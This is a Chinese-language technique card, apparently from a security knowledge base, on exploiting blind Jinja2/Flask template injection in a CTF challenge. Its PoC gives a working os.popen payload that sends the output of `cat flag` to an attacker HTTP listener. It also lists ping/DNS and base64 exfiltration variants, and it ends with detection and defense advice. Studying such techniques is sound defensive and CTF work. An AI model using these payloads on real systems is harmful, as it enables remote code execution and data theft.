---
id: web-python-ssti-jinja2-blind-curl-oob-exfil
title: Jinja2/Flask SSTI 全盲仅返回渲染成功或异常：os.popen 执行 curl，把 cat flag 的命令替换结果拼进 URL 路径外带到攻击者 HTTP 日志
type: scenario
domain: web
path: web/python/ssti
technique: jinja2-ssti-blind-curl-oob-exfil
tags:
- jinja2
- ssti
- flask
- blind
- oob
- curl
- exfiltration
- python
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V875
  verified_at: '2026-11-16T21:02:25+08:00'
  notes: 已对照原文与53张图核对：Level 3 代码 render_template_string 异常则 wrong/成功则 correct，卡片正确描述全盲信号；PoC 载荷 {{...__subclasses__()[132]...popen(curl http://192.168.0.105:8081/`cat flag`).read()}} 与原文脚本一致；图27监听日志 GET /flag{enjoy_flask_ssti} 404 证实外带信道。未验证点：PoC 未本机复跑；非组件漏洞，无受影响版本；frontmatter 按规范不含 sources/source_url。
url: /docs/web/python/ssti/web-python-ssti-jinja2-blind-curl-oob-exfil/
draft: false
kb_aliases:
- SSTI HTTP 外带
- curl 出网外带
- correct/wrong 盲 SSTI
- render_template_string 全盲
- 命令替换 URL 外带
---

## 一句话结论

当 SSTI 页面只用 `render_template_string` 是否抛异常来返回 correct/wrong、完全不回显模板输出时，仍可用 `os.popen` 执行 `curl http://attacker/<命令替换>`：`popen` 走 shell，URL 中反引号包住的 `cat flag` 先被执行并把结果替换进路径，攻击者 HTTP 服务日志收到该路径即可读出 flag。

## 原理

- **无回显不等于无执行**：模板引擎仍会对表达式求值并执行其中的 Python 代码；本场景只是把渲染结果丢弃、用 try/except 把「正常渲染」映射为 correct、「异常」映射为 wrong，输出通道被切断而执行原语仍在。
- **`os.popen` 经 shell 执行**：`os.popen(cmd)` 等价于 `/bin/sh -c cmd`，反引号（或 `$()`）的命令替换会先执行 `cat flag`，把输出字符串插入 curl 的 URL 中，再发起请求。
- **带外信道**：攻击者控制的 HTTP 服务（如 `python -m http.server`）会把请求行/路径写入日志；flag 出现在 URL 路径中，无需目标页面回显。URL 路径可容纳 `{}`、`_` 等字符，遇到会被编码/截断的字符时可先 base64 再拼入。
- **成立条件**：目标进程能主动出网到攻击者端口，且镜像/系统内有 curl（或 wget、ping、nslookup 等可出网工具）；SSTI 本身未启用沙箱。

## 触发条件

- 用户可控输入被拼进 Jinja2 模板并渲染（如 `render_template_string(code)`），未启用沙箱。
- 渲染结果不回显：页面只返回正确/错误、固定文案或纯状态码，但正常/异常路径可区分。
- 服务端可出网访问攻击者监听端口，且存在可用的命令行 HTTP/DNS 客户端。

## 利用步骤

1. 确认注入与盲信道：提交 `{{7*7}}` 观察 correct/wrong；再提交一条必错表达式（如未定义属性调用）对照异常响应，确认两条路径可区分。
2. 定位可利用子类索引：用脚本遍历 `"".__class__.__base__.__subclasses__()[i]`，以响应是否为 correct 或类名回显为 oracle，找到 `os._wrap_close` 等可经 `__init__.__globals__` 取到 `popen` 的类；索引随环境变化，不可硬编码。
3. 在攻击者主机启动 HTTP 监听：`python -m http.server 8081`。
4. 发送带 curl 的模板载荷，`popen` 的参数字符串中用反引号包裹 `cat flag`。
5. 在 HTTP 监听日志中读取请求路径，得到 flag。

## PoC

目标端载荷（模板写进 code 参数）：

```jinja2
{{"".__class__.__base__.__subclasses__()[132].__init__.__globals__["popen"]("curl http://192.168.0.105:8081/`cat flag`").read()}}
```

攻击者监听：

```bash
python -m http.server 8081
```

监听日志出现形如 `GET /flag{enjoy_flask_ssti}` 的请求即外带成功；模板输出是否回显无关紧要。

## 变体与关联

- **出网信道替换**：curl/wget 走 HTTP、`ping \`whoami\`.attacker.com` 或 nslookup 走 DNS（DNSLog）、写入可访问文件后 GET 读回；完全不能出网时改用 sleep 时间盲注或布尔报错盲注。
- **输出含空格/特殊字符**：在命令替换处再接 `|base64 -w0` 或 `|xxd -p`，把输出压成 URL 安全字符。
- **引号/下划线/关键字被过滤**：命令与属性名改由 request 参数携带或 `dict|join`/`attr`/编码构造（见关联卡）。
- **子类索引定位**：先枚举类名与索引，再固定该环境下的利用索引。
- 与「无回显写源码回读」「sleep 时间盲注」「反弹 shell」等卡同属无回显 SSTI 的出链信道，本卡特有部分是经 `os.popen` 执行 curl 的 HTTP 出网外带。

## 检测与防御

- **检测**：Web 进程异常主动外连；URL 路径含 flag 格式/随机域名；HTTP 服务日志中出现模板特征字符；WAF 记录 `popen`、`subclasses`、反引号等特征。
- **防御**：禁止用户输入进入模板源码，改用 `render_template` 传参；启用 Jinja2 沙箱并禁止属性遍历；限制应用出网（出站白名单）；收敛模板全局与内置函数；对 `{{`、`{%`、`__class__`、`__globals__`、`popen` 等做检测。
